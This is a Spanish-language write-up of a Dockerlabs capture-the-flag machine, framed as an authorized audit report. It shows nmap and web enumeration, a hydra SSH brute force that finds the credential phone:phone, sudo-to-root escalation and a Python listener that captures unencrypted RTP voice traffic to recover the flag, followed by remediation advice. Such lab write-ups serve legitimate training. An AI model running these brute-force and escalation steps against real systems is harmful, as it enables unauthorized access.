# Reporte de Auditoría de Seguridad — RED

**Aplicación:** Red - Central Teletonica
**Fecha:** 22 de noviembre de 2026 
**Objetivo:** `http://172.17.0.2/`
**Tipo de prueba:** Auditoría ofensiva autorizada en entorno aislado (Docker `172.17.0.0/16`)  
**Resultado general:** **COMPROMISO TOTAL CONFIRMADO** — ejecución remota de comandos y escalada a root.

---

## 1. Resumen ejecutivo

La evaluación del host `172.17.0.2` identificó un vector de compromiso encadenado que permitió obtener **ejecución remota de comandos (RCE)** sobre el sistema y, posteriormente, **privilegios de superusuario (root)**.

La superficie expuesta era mínima (SSH y Apache), pero una combinación de **información filtrada en el contenido web**, **comunicaciones VoIP sin cifrar en la red Docker**, **credenciales extremadamente débiles** y una **configuración sudo permisiva** hizo posible el compromiso completo.

### Hallazgos críticos

| ID | Hallazgo | Severidad | Impacto |
|---|---|---|---|
| RED-01 | Filtración de información en la página web (`ningunsistemaesseguro`) | Media | Pista directa de la frase de contraseña/flag |
| RED-02 | Tráfico VoIP RTP en claro con audio sensible | Alta | Recuperación de la frase de autenticación por interceptación pasiva |
| RED-03 | Credencial SSH débil (`phone:phone`) con autenticación por contraseña | **Crítica** | Acceso remoto inicial y ejecución de comandos |
| RED-04 | `phone ALL=(ALL) NOPASSWD: ALL` | **Crítica** | Escalada inmediata a root sin contraseña |
| RED-05 | Apache 2.4.52 desactualizado y cabeceras de seguridad ausentes | Baja/Media | Superficie de explotación y debilitamiento de defensa en profundidad |

**Estado final:** se obtuvo una shell remota como `phone`, se verificó ejecución arbitraria de comandos y se escaló a `root` mediante `sudo -n`. Además, se validó la flag del laboratorio: `ningun sistema es seguro`.

---

## 2. Alcance y metodología

### 2.1 Alcance

- **Host evaluado:** `172.17.0.2`
- **Red:** Docker bridge `172.17.0.0/16`, gateway `172.17.0.1`
- **Puertos detectados:** `22/tcp` (SSH), `80/tcp` (HTTP)
- **Sistema operativo:** Ubuntu 22.04.5 LTS
- **Servicios:**
  - OpenSSH 8.9p1 Ubuntu 3ubuntu0.18
  - Apache/2.4.52 (Ubuntu)

### 2.2 Metodología

1. Reconocimiento de red con `nmap`.
2. Enumeración web con `gobuster` y `nikto`.
3. Análisis de la imagen publicada en el sitio web (`red.png`): metadatos, chunks PNG y OCR.
4. Prueba de autenticación SSH y ejecución de comandos.
5. Enumeration local de privilegios y escalada.
6. Análisis pasivo del tráfico VoIP/RTP y reconstrucción del audio G.711.
7. Transcripción del audio mediante reconocimiento de voz.
8. Validación final de la flag del laboratorio.

---

## 3. Cronología técnica y evidencias

### 3.1 Reconocimiento de puertos

```bash
sudo nmap -sS -sC -sV -p- 172.17.0.2
```

Resultado relevante:

```text
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 ac:78:7d:bb:b3:6b:8a:e5:15:f2:b3:f7:94:ab:93:61 (ECDSA)
|_  256 05:05:5d:da:f2:61:4a:86:8b:68:a1:72:fa:70:67:39 (ED25519)
80/tcp open  http    Apache httpd 2.4.52 ((Ubuntu))
|_http-server-header: Apache/2.4.52 (Ubuntu)
|_http-title: Central Teletonica - Dockerlabs
```

### 3.2 Análisis web inicial

La página principal contenía:

```bash
curl -s http://172.17.0.2/
```

```html
<body>
    <h1>red ningunsistemaesseguro</h1>
    <img src="red.png">
</body>
```

La enumeración de directorios no reveló aplicaciones dinámicas ni endpoints administrativos:

```bash
gobuster dir -u http://172.17.0.2/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories-lowercase.txt -t 32 -x php,html,txt,zip,png 
```

```text
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
javascript           (Status: 301) [Size: 313] [--> http://172.17.0.2/javascript/]
index.html           (Status: 200) [Size: 472]
red.png              (Status: 200) [Size: 1652395]
server-status        (Status: 403) [Size: 275]
index.html           (Status: 200) [Size: 472]
```

```bash
nikto -h http://172.17.0.2 -nointeractive 2>/dev/null | head -100
```

```text
+ Server: Apache/2.4.52 (Ubuntu)
+ No CGI Directories found (use '-C all' to force check all possible dirs). CGI tests skipped.
+ [999990] OPTIONS: Allowed HTTP Methods: POST, OPTIONS, HEAD, GET .
+ [013587] /: Suggested security header missing: permissions-policy. See: https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Permissions-Policy
+ [013587] /: Suggested security header missing: referrer-policy. See: https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Referrer-Policy
+ [013587] /: Suggested security header missing: x-content-type-options. See: https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/X-Content-Type-Options
+ [013587] /: Suggested security header missing: content-security-policy. See: https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP
+ [013587] /: Suggested security header missing: strict-transport-security. See: https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Strict-Transport-Security
+ [600050] Apache/2.4.52 appears to be outdated (current is at least 2.4.68).
+ [007342] /: X-Frame-Options header is deprecated and was replaced with the Content-Security-Policy HTTP header with the frame-ancestors directive. See: https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/X-Frame-Options
+ [007352] /: The X-Content-Type-Options header is not set. This could allow the user agent to render the content of the site in a different fashion to the MIME type. See: https://www.netsparker.com/web-vulnerability-scanner/vulnerabilities/missing-content-type-header/
```

`nikto` reportó únicamente:

- Cabeceras de seguridad ausentes: CSP, HSTS, X-Content-Type-Options, Referrer-Policy, Permissions-Policy.
- Apache 2.4.52 desactualizado frente a versiones actuales.

### 3.3 Análisis de `red.png`

La imagen `red.png` (1408x768) contenía una captura de tráfico de red con paquetes RTP/UDP. No se encontró una carga útil incrustada explotable, pero el contenido visual constituyó una pista contextual del vector VoIP.

```bash
wget http://172.17.0.2/red.png
```

Metadatos examinados con `exiftool`:

```bash
exiftool -a -u -G1 red.png
```

```text
...
[PNG]           Raw Profile Type App 11         : (Binary data 12329 bytes, use -b option to extract)
...
```

Comprobamos si ExifTool está mostrando datos que no pertenecen al PNG:

```bash
exiftool -v3 red.png
```

```text
  [adding Raw profile type app11]
  | RawProfileTypeApp11 = .app11.    6072.4a50000100000001000017b06a756d620000001e6a756[snip]
  | - Tag 'Raw profile type app11' (12329 bytes):
  |     0000: 0a 61 70 70 31 31 0a 20 20 20 20 36 30 37 32 0a [.app11.    6072.]
  |     0010: 34 61 35 30 30 30 30 31 30 30 30 30 30 30 30 31 [4a50000100000001]
  |     0020: 30 30 30 30 31 37 62 30 36 61 37 35 36 64 36 32 [000017b06a756d62]
  |     0030: 30 30 30 30 30 30 31 65 36 61 37 35 36 64 36 34 [0000001e6a756d64]
  |     0040: 36 33 33 32 37 30 36 31 30 30 31 31 30 30 31 30 [6332706100110010]
  |     [snip 12249 bytes]
PNG orNT (1 bytes):
      1189: 01                                              [.]
PNG tEXt (37 bytes):
      1196: 64 61 74 65 3a 63 72 65 61 74 65 00 32 30 32 36 [date:create.2026]
      11a6: 2d 31 31 2d 30 31 54 30 36 3a 33 30 3a 30 37 2b [-11-01T06:30:07+]
      11b6: 30 30 3a 30 30                                  [00:00]
  [adding date:create]
```

Este último comando es especialmente útil porque muestra cómo ExifTool interpreta la estructura del archivo.

```text
Software/Perfil: Raw profile type app11 (C2PA/JUMBF)
Fechas: 2026-11-01
Chunk adicional: orNT
```

OCR sobre la imagen permitió identificar referencias a tráfico Ethernet/IP/UDP y direcciones tipo `192.168.1.x`, reforzando la hipótesis de interceptación de comunicaciones de voz. Subimos la imagen a la siguiente web: https://www.ocr.best/es/imagen-a-texto

```text
1847
Whezhut
Flo B We Go Saroots reccter Pinted Drilor (selp
Kali
...
Promo 45 08 3< 4f 531 40 1raes Froce 1895-2)-d3rx 1016 onthehdis AD)
> Ethernet [Ethernet. Lo:ooR60s1, rABt21&ncoco-C42102, 19 108, 1.8, 1090157, 2P P215 631-De1063 128133251. 760, 8233:22131 17711.1 13423:58299) >1CP LEP NFI771S3 09 AxOSEN 50110000. BASSS. 56.32.616 81. A 12 DIST-FOLEJ NATAJOM MTP/TLS (322)
0000 GS 60 00 3c 41 50 40 00 0000 43 00 00 3c 41 90 40 00 0000 43 00 00 30 40 50 60 00 0000 83 00 00 3c 41 91 00 00 0000 33 00-00 35 47 30 00 00 0000 OS 02 00 36 00 20 00 00 0000 40 00 00 20 42 30 00 00
OZ Betonino ter brico
40 06 28 29 30 00 00 85 40 00 20 25 08 40 00 80 40 00 30 40.00 80 00 09 40 68 90 00 00 40 00 00 40 00 20 02 02 60 80 80 40 00 00 05 86 80 00 60
E......
Ders Wran
Q
KALY
```

### 3.4 Acceso inicial y ejecución remota de comandos

Se probó autenticación SSH contra el usuario `phone`. La contraseña efectiva del sistema era extremadamente débil:

Como el titulo de la web hace referencia a telefonia, vamos a probar el usuario `phone` en hydra:

**http-title: Central Teletonica - Dockerlabs**

```bash
hydra -l phone -P /usr/share/wordlists/rockyou.txt ssh://172.17.0.2 -I -f
```

```text
...
[22][ssh] host: 172.17.0.2   login: phone   password: phone
[STATUS] attack finished for 172.17.0.2 (valid pair found)
1 of 1 target successfully completed, 1 valid password found
```

Conexión y ejecución remota de comandos mediante ssh:

```bash
ssh phone@172.17.0.2
```

Conexión obtenida:

```text
Welcome to Ubuntu 22.04.5 LTS (GNU/Linux 7.1.5+kali-amd64 x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

This system has been minimized by removing packages and content that are
not required on a system that users do not log into.

To restore this content, you can run the 'unminimize' command.
phone@b7dfd5644775:~$ id
uid=1000(phone) gid=1000(phone) groups=1000(phone)
phone@b7dfd5644775:~$ whoami
phone
phone@b7dfd5644775:~$ hostname
b7dfd5644775
phone@b7dfd5644775:~$
```

**Conclusión:** RCE confirmada como usuario `phone`.

### 3.5 Escalada de privilegios a root

Enumeración de privilegios:

```bash
sudo -l
```

Resultado:

```text
User phone may run the following commands on b7dfd5644775:
    (ALL) NOPASSWD: ALL
```

Ejecución como root:

```bash
sudo su -
```

Escalamiento como root obtenido:

```text
root@b7dfd5644775:~# id
uid=0(root) gid=0(root) groups=0(root)
root@b7dfd5644775:~# whoami
root
root@b7dfd5644775:~# hostname
b7dfd5644775
root@b7dfd5644775:~#
```

**Conclusión:** escalada a root confirmada sin necesidad de contraseña.

### 3.6 Tráfico VoIP y recuperación de la frase sensible

Dentro del contenedor se identificaron los artefactos:

```text
/home/phone/audio_voip.raw
/home/phone/transmitir_voz.py
```

El script `transmitir_voz.py` construye paquetes RTP sobre UDP:

```python
IP_DESTINO = "172.17.0.1"
PUERTO_DESTINO = 10000
SSRC_ID = 12345
PAYLOAD_TYPE = 0  # G.711 u-law
...
header_rtp = struct.pack("!BBHII", 128, PAYLOAD_TYPE, secuencia, timestamp, SSRC_ID)
paquete = IP(dst=IP_DESTINO)/UDP(sport=5062, dport=PUERTO_DESTINO)/Raw(load=header_rtp + datos_audio)
```

Utilizaremos Python con socket para recibir los paquetes UDP y extraer la carga útil RTP.

Creamos un archivo llamado receptor_voip.py:

```python
import socket
import struct
import time

IP_ESCUCHA = "0.0.0.0"
PUERTO_ESCUCHA = 10000

ARCHIVO_SALIDA = "audio_recibido.raw"

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sock.bind((IP_ESCUCHA, PUERTO_ESCUCHA))

print(f"[*] Escuchando UDP en {IP_ESCUCHA}:{PUERTO_ESCUCHA}")

paquetes = 0
bytes_audio = 0

try:
    with open(ARCHIVO_SALIDA, "wb") as audio:

        while True:
            paquete, origen = sock.recvfrom(65535)

            # Comprobar tamaño mínimo de cabecera RTP
            if len(paquete) < 12:
                continue

            # Extraer cabecera RTP
            byte1, byte2, secuencia, timestamp, ssrc = struct.unpack(
                "!BBHII", paquete[:12]
            )

            version = byte1 >> 6
            padding = (byte1 >> 5) & 1
            extension = (byte1 >> 4) & 1
            csrc_count = byte1 & 0x0F

            payload_type = byte2 & 0x7F

            if version != 2 or payload_type != 0:
                continue

            # Calcular inicio de la carga útil
            offset = 12 + (csrc_count * 4)

            if len(paquete) < offset:
                continue

            # Procesar extensión RTP, si existe
            if extension:
                if len(paquete) < offset + 4:
                    continue

                extension_length = struct.unpack(
                    "!H", paquete[offset + 2:offset + 4]
                )[0]

                offset += 4 + extension_length * 4

            if len(paquete) < offset:
                continue

            payload = paquete[offset:]

            # Eliminar padding RTP, si existe
            if padding:
                padding_length = payload[-1]

                if padding_length == 0 or padding_length > len(payload):
                    continue

                payload = payload[:-padding_length]

            audio.write(payload)

            paquetes += 1
            bytes_audio += len(payload)

            if paquetes % 100 == 0:
                print(
                    f"[+] Paquetes: {paquetes} | "
                    f"Bytes recibidos: {bytes_audio} | "
                    f"Origen: {origen}"
                )

except KeyboardInterrupt:
    print("\n[*] Recepción finalizada.")

finally:
    sock.close()
    print(f"[+] Total paquetes recibidos: {paquetes}")
    print(f"[+] Total bytes de audio: {bytes_audio}")
    print(f"[+] Archivo generado: {ARCHIVO_SALIDA}")

```

Ejecutamos primero el archivo receptor_voip.py y luego el archivo transmitir_voz.py desde el docker.

```bash
python3 receptor_voip.py 
```

```text
[*] Escuchando UDP en 0.0.0.0:10000

```

```bash
root@b7dfd5644775:/home/phone# python3 transmitir_voz.py
```

```text
[*] Transmitiendo audio hacia la interfaz docker0...
[+] Transmision finalizada.
```

Mientras se realiza la transmición, podemos ver como los paquetes son recibidos:

```text
[*] Escuchando UDP en 0.0.0.0:10000
[+] Paquetes: 100 | Bytes recibidos: 16000 | Origen: ('172.17.0.2', 5062)
[+] Paquetes: 200 | Bytes recibidos: 32000 | Origen: ('172.17.0.2', 5062)
```

Cortamos la recepcion una vez halla concluido la transmision del audio.

```text
[*] Recepción finalizada.
[+] Total paquetes recibidos: 210
[+] Total bytes de audio: 33600
[+] Archivo generado: audio_recibido.raw
```

Vamos a convertir el resultado (`audio_recibido.raw`) a WAV:

```bash
sox -t ul -r 8000 -c 1 audio_recibido.raw audio_recibido.wav
```

Al reproducir o decodificar el audio `audio_recibido.wav`, se escucha claramente el siguiente mensaje de voz sintetizado:

```text
"con este mensaje en dockerlabs ningun sistema es seguro"
```

Además, el sitio web mostraba la pista textual:

```text
red ningunsistemaesseguro
```

Esto permitió deducir la frase sensible `ningunsistemaesseguro`, utilizada también en la lógica de validación de `/login.sh`.


### 3.7 Validación de la flag

El script `/login.sh` encontrado en la raiz del docker compara usuario y contraseña con `ningunsistemaesseguro`:

```bash
printf 'ningunsistemaesseguro\nningunsistemaesseguro\n' | /login.sh
```

Salida:

```text
==================================================
        SISTEMA DE ACCESO RESTRINGIDO             
==================================================


[+] ¡ACCESO CONCEDIDO!
==================================================
tu bandera es ningun sistema es seguro
==================================================
```

---

## 4. Hallazgos detallados

### RED-01 — Filtración de información en contenido web

**Severidad:** Media  
**Ubicación:** `http://172.17.0.2/index.html`

El HTML exponía directamente una pista asociada a la frase de autenticación del laboratorio:

```html
<h1>red ningunsistemaesseguro</h1>
```

**Impacto:** reduce drásticamente el espacio de búsqueda de credenciales y revela contexto interno.

**Recomendación:** no publicar pistas, nombres internos, frases o datos de autenticación en páginas accesibles sin autenticación.

---

### RED-02 — Comunicación VoIP sin cifrar

**Severidad:** Alta  
**Ubicación:** tráfico UDP/RTP hacia `172.17.0.1:10000`

El audio se transmitía como RTP G.711 sin cifrar. Cualquier actor con acceso a la red Docker podía capturar los paquetes y reconstruir la conversación.

**Impacto:** interceptación pasiva de información sensible hablada, sin necesidad de autenticarse contra el servicio.

**Recomendación:**

- Utilizar SRTP con negociación segura (SDES con TLS o, preferiblemente, DTLS-SRTP / ZRTP).
- Segmentar la red de voz de la red de datos y de Docker.
- Aplicar autenticación mutua en los extremos de la comunicación.

---

### RED-03 — Credencial SSH débil y autenticación por contraseña habilitada

**Severidad:** Crítica  
**Credencial:** `phone:phone`

`sshd_config` tenía habilitada la autenticación por contraseña:

```text
PasswordAuthentication yes
```

**Impacto:** acceso remoto directo y ejecución arbitraria de comandos.

**Recomendación:**

- Deshabilitar `PasswordAuthentication` y usar claves SSH.
- Imponer políticas de contraseñas robustas y verificar contraseñas contra listas conocidas.
- Aplicar bloqueo por intentos fallidos (fail2ban) y MFA donde sea aplicable.

---

### RED-04 — Sudo sin contraseña para el usuario de aplicación

**Severidad:** Crítica  
**Configuración:**

```text
phone ALL=(ALL) NOPASSWD: ALL
```

**Impacto:** cualquier compromiso del usuario `phone` se convierte inmediatamente en compromiso total de root.

**Recomendación:**

- Eliminar la regla `NOPASSWD: ALL`.
- Aplicar privilegio mínimo, permitiendo solo comandos específicos si son estrictamente necesarios.
- Auditar periódicamente `/etc/sudoers` y `/etc/sudoers.d`.

---

### RED-05 — Apache desactualizado y cabeceras de seguridad ausentes

**Severidad:** Baja/Media  
**Versión detectada:** Apache/2.4.52 (Ubuntu)

`nikto` identificó la ausencia de múltiples cabeceras de seguridad:

```text
Content-Security-Policy
Strict-Transport-Security
X-Content-Type-Options
Referrer-Policy
Permissions-Policy
```

**Impacto:** mayor superficie de exposición y menor resistencia frente a ataques web cliente, clickjacking o MIME sniffing.

**Recomendación:**

- Actualizar Apache a una versión soportada.
- Añadir cabeceras de seguridad apropiadas.
- Mantener un proceso formal de gestión de parches.

---

## 5. Conclusión

El laboratorio fue comprometido de extremo a extremo. Aunque el servicio web no presentaba una vulnerabilidad de inyección directa, la información expuesta y la transmisión de voz en claro permitieron recuperar una frase sensible que, combinada con credenciales SSH triviales y una configuración sudo excesivamente permisiva, derivó en ejecución remota de comandos y control total como root.

**Flag validada:** `ningun sistema es seguro`

**Resultado final:** auditoría completada con éxito.
